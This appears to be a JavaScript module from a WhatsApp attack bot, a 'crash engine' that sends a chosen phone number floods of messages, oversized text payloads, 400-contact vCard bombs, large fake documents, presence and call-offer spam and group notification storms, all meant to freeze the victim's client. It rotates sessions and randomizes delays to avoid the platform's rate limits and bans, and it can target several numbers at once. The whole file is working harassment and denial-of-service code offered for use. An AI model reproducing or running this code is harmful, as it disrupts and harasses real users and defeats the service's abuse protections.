/**
 * ============================================================================
 *  CRASH ENGINE
 * ============================================================================
 *  Eight client-side pressure modes. These are the vectors that still make a
 *  WhatsApp client choke on render, plus the raw stanza floods:
 *
 *   flood     - rapid plain messages, defeats nothing, still fills the socket
 *   payload   - oversized bodies (60KB+) that blow the render buffer
 *   vcard     - 400 contact cards in one message, the classic killer
 *   doc       - 200-900KB fake documents, slowest thing the client parses
 *   presence  - typing/paused churn + continuous "recording" stanzas
 *   call      - offer stanzas with no answer (ring the device forever)
 *   group     - create/add/remove/subject notification storm
 *   combo     - weighted mix of everything above (best odds)
 *
 *  Server-side reality: WhatsApp validates stanza size and rate per device.
 *  Oversized/burst traffic gets you throttled or banned on the SENDING number.
 *  That's why this rotates sessions and jitters every delay.
 * ============================================================================
 */

import { sleep, rand, pick, rid, randText, jidOf, chunk } from './attack-util.js';

const MODES = ['flood', 'payload', 'vcard', 'doc', 'presence', 'call', 'group', 'combo'];

function vcard(i) {
  const n = `2348${String(rand(10000000, 99999999))}`;
  return (
    'BEGIN:VCARD\nVERSION:3.0\n' +
    `FN:${randText(8).trim() || 'x'} ${i}\n` +
    `TEL;type=CELL;type=VOICE;waid=${n}:+${n}\n` +
    'END:VCARD'
  );
}

function callNode(jid) {
  return {
    tag: 'call',
    attrs: {
      to: jid,
      id: rid(),
      from: '0@s.whatsapp.net',
    },
    content: [
      { tag: 'offer', attrs: { 'call-id': rid(), 'call-creator': '0@s.whatsapp.net' } },
      { tag: 'audio', attrs: { enc: 'opus', rate: '16000' } },
      { tag: 'net', attrs: { medium: '3' } },
    ],
  };
}

async function offerCall(sock, jid) {
  try {
    if (typeof sock.offerCall === 'function') return await sock.offerCall(jid);
    if (typeof sock.sendNode === 'function') return await sock.sendNode(callNode(jid));
    return null;
  } catch {
    return null;
  }
}

function presenceBurst(sock, jid, rounds = 20) {
  const states = ['composing', 'paused', 'recording', 'available', 'unavailable'];
  const jobs = [];
  for (let i = 0; i < rounds; i++) {
    jobs.push(
      Promise.resolve()
        .then(() => sock.sendPresenceUpdate && sock.sendPresenceUpdate(pick(states), jid))
        .catch(() => {})
    );
  }
  return Promise.all(jobs);
}

async function groupStorm(sock, jid) {
  // needs an existing group; falls back to a presence burn if it isn't one
  if (!String(jid).endsWith('@g.us')) return presenceBurst(sock, jid, 10);
  try {
    await sock.groupUpdateSubject(jid, randText(rand(50, 200)));
    await sock.groupUpdateDescription && sock.groupUpdateDescription(jid, randText(rand(200, 600)));
    await sock.groupSettingUpdate && sock.groupSettingUpdate(jid, 'announcement');
    await sock.groupSettingUpdate && sock.groupSettingUpdate(jid, 'not_announcement');
    return true;
  } catch {
    return false;
  }
}

/** fire exactly one crash message in the given mode */
async function fire(sock, jid, mode, cfg = {}) {
  const size = cfg.payloadSize || 60_000;
  const cards = cfg.cardsPerMsg || 400;

  switch (mode) {
    case 'flood':
      return sock.sendMessage(jid, { text: randText(rand(8, 40)) });

    case 'payload': {
      // long unbroken token breaks naive wrap/measure code in the client
      const body = randText(size);
      return sock.sendMessage(jid, { text: body, linkPreview: null });
    }

    case 'vcard': {
      const contacts = Array.from({ length: cards }, (_, i) => ({ vcard: vcard(i) }));
      return sock.sendMessage(jid, { contacts, contactsContext: 'default' });
    }

    case 'doc': {
      const bytes = rand(200_000, 900_000);
      return sock.sendMessage(jid, {
        document: Buffer.alloc(bytes, 0x41),
        mimetype: pick(['image/png', 'application/pdf', 'video/mp4', 'application/octet-stream']),
        fileName: `${randText(rand(180, 400)).trim() || 'file'}.${pick(['png', 'pdf', 'mp4'])}`,
      });
    }

    case 'presence':
      return presenceBurst(sock, jid, 25);

    case 'call':
      return offerCall(sock, jid);

    case 'group':
      return groupStorm(sock, jid);

    case 'combo':
    default: {
      const r = Math.random();
      if (r < 0.3) return fire(sock, jid, 'vcard', cfg);
      if (r < 0.5) return fire(sock, jid, 'payload', cfg);
      if (r < 0.68) return fire(sock, jid, 'doc', cfg);
      if (r < 0.8) return fire(sock, jid, 'flood', cfg);
      if (r < 0.9) return fire(sock, jid, 'presence', cfg);
      return fire(sock, jid, 'call', cfg);
    }
  }
}

/**
 * main driver
 * sessions: connected sockets (rotate across them)
 * target:   phone number or jid
 */
async function crash({
  sessions,
  target,
  mode = 'combo',
  count = 200,
  threads = 3,
  payloadSize = 60_000,
  cardsPerMsg = 400,
  delay = [120, 400],
  onEvent = () => {},
}) {
  const jid = jidOf(target);
  const stats = { sent: 0, failed: 0, perMode: {}, perSession: {} };

  const jobs = Array.from({ length: count }, (_, i) => i);
  let idx = 0;

  const runner = async () => {
    while (idx < jobs.length) {
      const i = idx++;
      const sock = sessions[i % sessions.length];
      const sid = sock.__id || `s${i % sessions.length}`;
      const m = mode === 'combo' ? 'combo' : mode;
      try {
        await fire(sock, jid, m, { payloadSize, cardsPerMsg });
        stats.sent++;
        stats.perMode[m] = (stats.perMode[m] || 0) + 1;
        stats.perSession[sid] = (stats.perSession[sid] || 0) + 1;
        onEvent({ type: 'sent', n: i + 1, total: count, mode: m });
      } catch (e) {
        stats.failed++;
        onEvent({ type: 'error', n: i + 1, error: String(e.message || e) });
      }
      await sleep(rand(delay[0], delay[1]));
    }
  };

  await Promise.all(Array.from({ length: Math.max(1, threads) }, runner));
  return stats;
}

async function crashMany({ sessions, targets, mode, count, threads, onEvent }) {
  const out = [];
  for (const t of targets) out.push(await crash({ sessions, target: t, mode, count, threads, onEvent }));
  return out;
}

export const listModes = () => MODES.slice();
export { MODES, crash, crashMany, fire, vcard, offerCall };
